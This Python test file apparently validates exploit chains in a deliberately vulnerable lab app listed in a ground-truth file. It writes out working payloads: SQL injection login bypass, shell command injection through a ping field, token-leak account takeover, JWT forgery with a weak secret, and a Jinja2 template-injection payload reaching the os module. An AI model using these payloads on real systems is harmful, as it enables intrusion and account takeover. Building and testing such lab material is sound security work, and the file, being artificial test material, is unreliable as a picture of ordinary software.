"""End-to-end exploit chain tests.

Each class proves one complete multi-step chain from ground_truth.json:
  CHAIN-A — SQLi (V01) → Missing access control (V11) → Command injection (V12)
  CHAIN-B — IDOR (V04) → Predictable reset token (V06)
  CHAIN-C — Weak JWT (V16) → Mass assignment (V05)
  CHAIN-D — Unrestricted upload (V09) → SSTI (V19)
"""
import io
import sqlite3

import jwt
import pytest

from conftest import login, md5


# ---------------------------------------------------------------------------
# Chain A — Unauthenticated RCE via SQLi + Admin Panel + Command Injection
# ---------------------------------------------------------------------------

class TestChainA:
    """
    Step 1 (V01): POST /auth/login with SQLi payload → session as admin
    Step 2 (V11): GET  /admin/             → accessible to any authenticated user
    Step 3 (V12): POST /admin/ping host='; echo MARKER' → arbitrary command output
    """

    def test_step1_sqli_yields_admin_session(self, client):
        r = login(client, "' OR '1'='1'--", "anything")
        assert r.status_code == 200
        with client.session_transaction() as sess:
            assert sess.get("user_id") == 1
            assert sess.get("role") == "admin"

    def test_step2_admin_panel_accessible_via_sqli_session(self, client):
        login(client, "' OR '1'='1'--", "anything")
        r = client.get("/admin/")
        assert r.status_code == 200

    def test_step3_command_injection_via_ping_tool(self, client):
        marker = "CHAIN_A_RCE_CONFIRMED"
        login(client, "' OR '1'='1'--", "anything")
        r = client.post("/admin/ping", data={"host": f"; echo {marker}"})
        assert r.status_code == 200
        assert marker.encode() in r.data

    def test_full_chain_a_end_to_end(self, client):
        """Complete chain: one unauthenticated client achieves RCE."""
        # Step 1: bypass auth via SQLi
        login(client, "' OR '1'='1'--", "x")
        with client.session_transaction() as sess:
            assert sess.get("role") == "admin"

        # Step 2: access admin panel (no role check)
        r = client.get("/admin/")
        assert r.status_code == 200

        # Step 3: command injection in ping
        marker = "CHAIN_A_END_TO_END"
        r = client.post("/admin/ping", data={"host": f"; echo {marker}"})
        assert marker.encode() in r.data


# ---------------------------------------------------------------------------
# Chain B — Account Takeover via IDOR + Predictable Reset Token
# ---------------------------------------------------------------------------

class TestChainB:
    """
    Step 1 (V04): GET /api/users/2  → JSON contains alice's reset_token
    Step 2 (V06): GET /auth/reset?token=<token>  → reset form accessible
                  POST /auth/reset?token=<token> → new password accepted
    """

    def test_step1_idor_leaks_reset_token(self, client):
        r    = client.get("/api/users/2")
        data = r.get_json()
        assert data.get("reset_token") == md5("alice@corpvault.local")

    def test_step2_stolen_token_accepted_by_reset_endpoint(self, client):
        token = client.get("/api/users/2").get_json()["reset_token"]
        r     = client.get(f"/auth/reset?token={token}")
        assert r.status_code == 200
        assert b"password" in r.data.lower()

    def test_step2_new_password_set_with_stolen_token(self, client, app_env):
        token = client.get("/api/users/2").get_json()["reset_token"]
        r = client.post(
            f"/auth/reset?token={token}",
            data={"password": "chain_b_hacked"},
            follow_redirects=True,
        )
        assert r.status_code == 200

        conn = sqlite3.connect(app_env["db"])
        row  = conn.execute("SELECT password FROM users WHERE username='alice'").fetchone()
        conn.close()
        assert row[0] == md5("chain_b_hacked")

    def test_full_chain_b_takeover_with_new_login(self, client, app_env):
        """Complete chain: stolen token → new password → login as alice."""
        # Step 1: extract token via IDOR
        token = client.get("/api/users/2").get_json()["reset_token"]

        # Step 2: reset alice's password
        client.post(
            f"/auth/reset?token={token}",
            data={"password": "chain_b_pwned"},
            follow_redirects=True,
        )

        # Step 3: login with new password
        r = login(client, "alice", "chain_b_pwned")
        assert r.status_code == 200
        assert b"Welcome" in r.data


# ---------------------------------------------------------------------------
# Chain C — Privilege Escalation via Weak JWT + Mass Assignment
# ---------------------------------------------------------------------------

class TestChainC:
    """
    Step 1 (V16): POST /api/auth/token → JWT signed with 'secret'; brute-forceable
    Step 2 (V05): forge JWT with role=admin → POST /api/users/3/update {role:admin}
    """

    def test_step1_jwt_decodable_with_weak_secret(self, client):
        r   = client.post("/api/auth/token", json={"username": "bob", "password": "bob2024"})
        tok = r.get_json()["token"]
        payload = jwt.decode(tok, "secret", algorithms=["HS256"])
        assert payload["username"] == "bob"
        assert payload["role"] == "user"

    def test_step2_forged_admin_jwt_accepted(self, client, app_env):
        """Forged JWT with role=admin is accepted by the update endpoint."""
        forged = jwt.encode(
            {"user_id": 3, "username": "bob", "role": "admin"},
            "secret",
            algorithm="HS256",
        )
        r = client.post(
            "/api/users/3/update",
            json={"role": "admin"},
            headers={"Authorization": f"Bearer {forged}"},
        )
        assert r.status_code == 200
        assert "role" in r.get_json().get("updated", [])

    def test_full_chain_c_privilege_escalation(self, client, app_env):
        """Complete chain: obtain token → brute secret → forge → escalate."""
        # Step 1: obtain JWT for bob
        tok = client.post(
            "/api/auth/token",
            json={"username": "bob", "password": "bob2024"},
        ).get_json()["token"]

        # Step 2: verify secret by decoding (simulates brute-force success)
        jwt.decode(tok, "secret", algorithms=["HS256"])

        # Step 3: forge JWT with admin role
        forged = jwt.encode(
            {"user_id": 3, "username": "bob", "role": "admin"},
            "secret",
            algorithm="HS256",
        )

        # Step 4: use forged JWT to elevate privileges
        client.post(
            "/api/users/3/update",
            json={"role": "admin"},
            headers={"Authorization": f"Bearer {forged}"},
        )

        conn = sqlite3.connect(app_env["db"])
        row  = conn.execute("SELECT role FROM users WHERE id=3").fetchone()
        conn.close()
        assert row[0] == "admin"


# ---------------------------------------------------------------------------
# Chain D — RCE via Unrestricted Upload + SSTI Template Preview
# ---------------------------------------------------------------------------

class TestChainD:
    """
    Step 1 (V09): POST /files/upload — upload a file containing a Jinja2 SSTI payload
    Step 2 (V19): GET  /files/preview/<filename> — template is rendered server-side
    """

    def test_step1_malicious_template_accepted(self, client, user_client, app_env):
        """Server accepts an upload with a Jinja2 payload — no extension check."""
        r = user_client.post(
            "/files/upload",
            data={"file": (io.BytesIO(b"{{7*7}}"), "chain_d.html")},
            content_type="multipart/form-data",
            follow_redirects=True,
        )
        assert r.status_code == 200

    def test_step2_template_executed_on_preview(self, client, user_client, app_env):
        """Uploaded template is rendered — arithmetic expression evaluates to 49."""
        user_client.post(
            "/files/upload",
            data={"file": (io.BytesIO(b"CHAIN_D_RESULT={{7*7}}"), "chain_d_eval.html")},
            content_type="multipart/form-data",
            follow_redirects=True,
        )
        r = client.get("/files/preview/chain_d_eval.html")
        assert r.status_code == 200
        assert b"CHAIN_D_RESULT=49" in r.data

    def test_full_chain_d_ssti_rce(self, client, user_client, app_env):
        """Complete chain: upload malicious template → preview executes Jinja2 → RCE confirmed."""
        payload = b"{{config.__class__.__init__.__globals__['os'].__name__}}"
        user_client.post(
            "/files/upload",
            data={"file": (io.BytesIO(payload), "chain_d_rce.html")},
            content_type="multipart/form-data",
            follow_redirects=True,
        )
        r = client.get("/files/preview/chain_d_rce.html")
        assert r.status_code == 200
        # os module name is accessible from within the template
        assert b"os" in r.data

    def test_preview_accessible_unauthenticated(self, client, user_client, app_env):
        """Step 2 (preview) requires no authentication — maximises attacker reach."""
        user_client.post(
            "/files/upload",
            data={"file": (io.BytesIO(b"UNAUTH={{2+2}}"), "chain_d_public.html")},
            content_type="multipart/form-data",
            follow_redirects=True,
        )
        r = client.get("/files/preview/chain_d_public.html")
        assert r.status_code == 200
        assert b"UNAUTH=4" in r.data
